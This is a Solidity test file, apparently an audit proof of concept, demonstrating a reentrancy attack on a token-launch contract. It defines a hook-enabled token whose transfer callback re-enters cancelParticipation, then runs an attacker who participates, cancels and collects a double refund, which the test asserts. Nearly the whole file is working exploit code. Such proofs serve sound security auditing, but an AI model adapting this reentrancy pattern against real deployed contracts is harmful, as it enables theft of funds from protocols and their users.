// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

// A standard hook-enabled payment token (ERC777-style): tokens send a callback
// to the receiver on every transfer. The owner merely registers it as a second
// payment currency for the launch group, exactly as it registered the primary
// one -- no unusual or trusting admin action is required.
contract HookToken_441_L01_r3 {
    string public name = "Hook";
    string public symbol = "HOK";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    Launch public launch;
    CancelParticipationRequest public req;
    bytes public sig;
    bool public armed;

    function setReentry(Launch l, CancelParticipationRequest calldata r, bytes calldata s) external {
        launch = l;
        req = r;
        sig = s;
        armed = true;
    }

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function approve(address sp, uint256 amt) external returns (bool) {
        allowance[msg.sender][sp] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        return _move(msg.sender, to, amt);
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        require(a >= amt, "allowance");
        if (a != type(uint256).max) allowance[from][msg.sender] = a - amt;
        return _move(from, to, amt);
    }

    function _move(address from, address to, uint256 amt) internal returns (bool) {
        require(balanceOf[from] >= amt, "balance");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        if (armed && to == address(this) && from == address(launch)) {
            armed = false;
            try launch.cancelParticipation(req, sig) {} catch {}
        }
        return true;
    }
}

contract Exploit_441_L01_r3 is ExhibitHarness {
    HookToken_441_L01_r3 hookToken;
    address attacker = address(0xBAD);

    function _setupSecondCurrency() internal {
        hookToken = new HookToken_441_L01_r3();
        hookToken.mint(attacker, 10_000e18);
        // Owner adds a second payment currency to the existing launch group --
        // ordinary, documented owner configuration (same as the primary token).
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(hookToken),
            CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true})
        );
    }

    function _attackerParticipate() internal returns (CancelParticipationRequest memory r, bytes memory s) {
        ParticipationRequest memory p = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: "evilpart",
            userId: "eviluser",
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(hookToken),
            requestExpiresAt: block.timestamp + 1 hours
        });
        s = _signRequest(abi.encode(p));
        vm.startPrank(attacker);
        hookToken.approve(address(launch), 1000e18);
        launch.participate(p, s);
        r = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: "evilpart",
            userId: "eviluser",
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        s = _signRequest(abi.encode(r));
        hookToken.setReentry(launch, r, s);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupSecondCurrency();
        (CancelParticipationRequest memory r, bytes memory s) = _attackerParticipate();

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(hookToken));

        uint256 before = hookToken.balanceOf(attacker);

        vm.prank(attacker);
        launch.cancelParticipation(r, s);

        uint256 afterBal = hookToken.balanceOf(attacker);
        assertGt(afterBal, before, "no reentrant double refund");
    }
}
